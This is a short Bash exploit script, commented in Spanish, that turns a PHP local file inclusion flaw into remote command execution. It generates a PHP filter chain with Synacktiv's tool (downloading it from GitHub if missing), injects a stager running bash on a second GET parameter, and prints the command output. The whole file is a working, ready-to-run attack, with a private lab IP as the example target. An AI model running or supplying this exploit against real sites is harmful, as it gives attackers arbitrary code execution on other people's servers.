#!/usr/bin/env bash
# ============================================================================
#  lfi_rce.sh - LFI a RCE mediante PHP Filter Chains (technique: Synacktiv)
#  Para LFIs que usan include() sin filtrar sobre un parámetro GET.
#
#  Trucos incluidos:
#    - Stager corto (27 chars) para saltarse el LimitRequestLine (~8KB) de Apache
#    - El comando real viaja en un segundo parámetro (?x=...) interpolado
#      por PHP con $_GET[x], evitando cadenas gigantes
#    - El output del comando se devuelve en la respuesta HTTP (backticks)
#
#  Uso:
#     ./lfi_rce.sh <url> <param_lfi> "<comando>"
#  Ejemplo:
#     ./lfi_rce.sh http://172.17.0.2/index.php studio "id; hostname"
# ============================================================================
set -euo pipefail

URL=${1:?Uso: $0 <url> <param_lfi> "<comando>"}
PARAM=${2:?Uso: $0 <url> <param_lfi> "<comando>"}
CMD=${3:?Uso: $0 <url> <param_lfi> "<comando>"}
GEN="${GEN:-/tmp/opencode/php_filter_chain_generator.py}"

[[ -f "$GEN" ]] || {
    echo "[!] Generador no encontrado. Descargandolo..."
    curl -s -o "$GEN" --max-time 15 \
        https://raw.githubusercontent.com/synacktiv/php_filter_chain_generator/main/php_filter_chain_generator.py
}

echo "[*] Generando filter chain..."
CHAIN=$(python3 "$GEN" --chain '<?= `bash -c "$_GET[x]"`;?>' 2>/dev/null \
        | grep -oE "php://filter[^\"' ]*" | head -1)

[[ ${#CHAIN} -gt 100 && ${#CHAIN} -lt 8000 ]] || { echo "[!] Chain sospechosa (${#CHAIN} chars)"; exit 1; }
echo "[+] Chain OK (${#CHAIN} chars, limite Apache ~8190)"

echo "[*] Ejecutando: $CMD"
curl -s -m 30 -G "$URL" \
    --data-urlencode "$PARAM=$CHAIN" \
    --data-urlencode "x=$CMD"
